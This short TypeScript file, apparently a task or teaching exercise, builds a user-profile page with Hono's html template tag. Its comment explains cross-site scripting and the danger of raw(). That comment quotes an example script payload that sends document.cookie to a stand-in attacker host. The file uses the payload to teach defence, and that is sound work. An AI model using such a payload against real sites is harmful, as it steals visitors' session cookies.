// Cross-site scripting (XSS) is a page that prints user input as markup. A
// bio of "<script>fetch("https://evil.invalid/?c=" + document.cookie)</script>"
// then runs in the browser of everyone who views the profile, signed in as
// them. html`...` escapes every value, so "<" arrives as "&lt;" and the
// browser shows it as text. raw() switches that off: it says "this string
// is already safe HTML". That is true of a constant you wrote, never of
// anything a user typed, even after you added a few tags of your own:
//
//	html`<p>${comment}</p>`;          // escaped, safe
//	html`${raw("<hr>")}`;             // a constant, safe
//
// Done when: `profilePage` shows each line of the bio on its own line, with a
// `<br>` between two lines, and any markup a user puts in the name or bio is
// shown as text.
import { html } from "hono/html";

export type Profile = { name: string; bio: string };

export function profilePage(profile: Profile): ReturnType<typeof html> {
	const lines = profile.bio.split("\n").map((line, i) => (i === 0 ? html`${line}` : html`<br>${line}`));
	return html`<article><h1>${profile.name}</h1><p class="bio">${lines}</p></article>`;
}
